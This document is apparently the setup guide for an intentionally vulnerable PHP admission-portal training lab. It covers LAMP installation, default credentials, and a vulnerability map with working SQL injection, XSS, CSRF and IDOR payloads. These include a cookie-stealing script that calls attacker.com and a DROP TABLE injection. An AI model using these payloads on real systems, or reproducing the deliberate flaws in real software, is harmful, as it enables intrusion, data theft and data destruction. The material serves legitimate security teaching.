# UniAdmit — Cybersecurity Lab Setup Guide

> ⚠️ **Educational Use Only.** This application is intentionally vulnerable. Never deploy on a public server.

---

## Prerequisites

- Kali Linux (or any Debian/Ubuntu-based distro)
- Apache2 + PHP + MariaDB (LAMP stack)

---

## Step 1 — Install the LAMP Stack

```bash
sudo apt update && sudo apt upgrade -y
sudo apt install apache2 php php-mysqli mariadb-server -y
```

---

## Step 2 — Start Services

```bash
sudo systemctl start apache2
sudo systemctl start mariadb
sudo systemctl enable apache2
sudo systemctl enable mariadb
```

Verify both are running:
```bash
sudo systemctl status apache2
sudo systemctl status mariadb
```

---

## Step 3 — Set Up MariaDB

Run the secure installation (optional for a local lab):
```bash
sudo mysql_secure_installation
# Press Enter for current root password (none)
# Set root password: No (for easy lab access) or Yes if preferred
# Remove anonymous users: Y
# Disallow root login remotely: Y
# Remove test database: Y
# Reload privilege tables: Y
```

Log in to MariaDB:
```bash
sudo mysql -u root
```

Then run inside the MySQL shell:
```sql
CREATE USER IF NOT EXISTS 'root'@'localhost' IDENTIFIED BY '';
GRANT ALL PRIVILEGES ON *.* TO 'root'@'localhost';
FLUSH PRIVILEGES;
EXIT;
```

---

## Step 4 — Import the Database

```bash
sudo mysql -u root < /var/www/html/admission_portal/database.sql
```

Verify:
```bash
sudo mysql -u root -e "USE admission_portal; SHOW TABLES; SELECT * FROM users;"
```

---

## Step 5 — Deploy the Application

Copy the project to Apache's web root:
```bash
sudo cp -r /path/to/admission_portal /var/www/html/
sudo chown -R www-data:www-data /var/www/html/admission_portal
sudo chmod -R 755 /var/www/html/admission_portal
```

If you cloned/extracted directly:
```bash
sudo chown -R www-data:www-data /var/www/html/admission_portal
```

---

## Step 6 — Configure Apache (if needed)

Enable mod_rewrite:
```bash
sudo a2enmod rewrite
sudo systemctl restart apache2
```

Check PHP is working:
```bash
echo "<?php phpinfo(); ?>" | sudo tee /var/www/html/info.php
# Visit http://localhost/info.php
```

---

## Step 7 — Access the Application

Open your browser and navigate to:
```
http://localhost/admission_portal/
```

### Default Credentials

| Role    | Username   | Password    |
|---------|------------|-------------|
| Admin   | admin      | admin123    |
| Student | john_doe   | password123 |
| Student | jane_smith | jane2024    |

---

## Vulnerability Map

### SQL Injection (SQLi)

| Location | Type | Payload Example |
|----------|------|-----------------|
| `php/login.php` | Auth Bypass | `' OR '1'='1` in username |
| `php/search.php?q=` | Error-based / UNION | `' UNION SELECT 1,username,password,email,role,full_name,created_at FROM users-- -` |
| `php/apply.php` | Blind INSERT | `test', (SELECT password FROM users WHERE username='admin'), '...` |
| `admin/users.php?search=` | UNION-based | See above pattern |
| `admin/dashboard.php` POST | Stacked | `app_id=1; DROP TABLE applications;-- -` |

**Login Auth Bypass:**
```
Username: ' OR '1'='1
Password: anything
```

**UNION Attack (search):**
```
http://localhost/admission_portal/php/search.php?q=' UNION SELECT 1,username,password,email,role,full_name,created_at FROM users-- -
```

**SQLMap automation:**
```bash
sqlmap -u "http://localhost/admission_portal/php/search.php?q=test" \
  --dbs --batch --level=3 --risk=2
```

---

### Cross-Site Scripting (XSS)

#### Reflected XSS
URL: `php/search.php?q=`
```
http://localhost/admission_portal/php/search.php?q=<script>alert('XSS')</script>
```

#### Stored XSS
- **Contact form** (`php/contact.php`): Inject into the `message` field. Payload stored in DB, executes when admin views messages.
- **Application form** (`php/apply.php`): Inject into `statement` field. Executes in admin dashboard.
- **Announcements** (`admin/announcements.php`): Inject into `content`. Executes on homepage and dashboard.

**Payloads:**
```html
<script>alert('Stored XSS')</script>
<img src=x onerror="alert(document.cookie)">
<svg onload="alert(1)">
<iframe src="javascript:alert('XSS')">
<!-- Cookie stealer: -->
<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
```

---

### Cross-Site Request Forgery (CSRF)

The profile update and status change forms have no CSRF tokens.

**Attack Page:** Open `csrf_demo.html` in a browser while logged in as a student.

**Manual Attack:**
1. Log in to UniAdmit as `john_doe`
2. Open `csrf_demo.html` (can serve from any other port: `python3 -m http.server 8080`)
3. Click "Click here to win a prize!" — it will POST to the profile update endpoint

**Auto-submit Attack:**
```html
<!-- Save as evil.html, serve from port 8080 -->
<form action="http://localhost/admission_portal/php/profile.php" method="POST" id="f">
  <input name="full_name" value="Hacked">
  <input name="email" value="pwned@evil.com">
  <input name="password" value="hacked123">
</form>
<script>document.getElementById('f').submit();</script>
```

---

### Insecure Direct Object Reference (IDOR)

Student dashboard accepts `?id=` parameter with no authorization:
```
http://localhost/admission_portal/dashboard.php?id=1
http://localhost/admission_portal/dashboard.php?id=2
```
Any logged-in student can view any other student's application.

---

### Other Vulnerabilities Present

| Vulnerability | Location | Details |
|---------------|----------|---------|
| Plain text passwords | `users` table | No hashing at all |
| Verbose errors | Login, config | DB errors exposed in UI |
| No rate limiting | Login page | Brute force possible |
| Sensitive data exposure | `admin/users.php` | Passwords visible in table |
| Broken Access Control | Role stored in session | Elevated via SQLi login |
| Missing security headers | All pages | No CSP, X-Frame-Options, etc. |

---

## Tools for Testing

```bash
# SQLMap
sqlmap -u "http://localhost/admission_portal/php/login.php" \
  --data="username=test&password=test" --dbs --batch

# Nikto (web vulnerability scanner)
nikto -h http://localhost/admission_portal/

# Burp Suite (proxy) — set browser proxy to 127.0.0.1:8080
# Intercept login POST, modify parameters

# XSStrike (XSS scanner)
pip install xsstrike
xsstrike -u "http://localhost/admission_portal/php/search.php?q=test"
```

---

## Resetting the Database

```bash
sudo mysql -u root < /var/www/html/admission_portal/database.sql
```

---

## File Structure

```
admission_portal/
├── index.php               ← Homepage
├── dashboard.php           ← Student dashboard (IDOR)
├── csrf_demo.html          ← CSRF attack demo page
├── database.sql            ← DB schema + seed data
├── SETUP.md                ← This file
├── css/
│   └── style.css
├── js/
│   └── main.js
├── php/
│   ├── config.php          ← DB connection (credentials exposed)
│   ├── login.php           ← SQLi auth bypass
│   ├── register.php        ← SQLi, plain text passwords
│   ├── logout.php
│   ├── apply.php           ← SQLi + Stored XSS
│   ├── search.php          ← SQLi + Reflected XSS
│   ├── profile.php         ← CSRF + SQLi
│   └── contact.php         ← Stored XSS + SQLi
├── admin/
│   ├── dashboard.php       ← Admin panel (CSRF, XSS)
│   ├── users.php           ← SQLi, exposed passwords
│   └── announcements.php   ← Stored XSS
└── includes/
    ├── nav.php
    └── footer.php
```

---

## Quick Troubleshooting

| Problem | Fix |
|---------|-----|
| "Connection failed" error | Run `sudo systemctl start mariadb` |
| 403 Forbidden | `sudo chown -R www-data:www-data /var/www/html/admission_portal` |
| PHP not executing | `sudo apt install php php-mysqli libapache2-mod-php` then restart apache |
| Blank page | Check `sudo tail -f /var/log/apache2/error.log` |
| MariaDB auth error | Ensure root has no password: `sudo mysql -u root -e "ALTER USER 'root'@'localhost' IDENTIFIED BY '';"` |
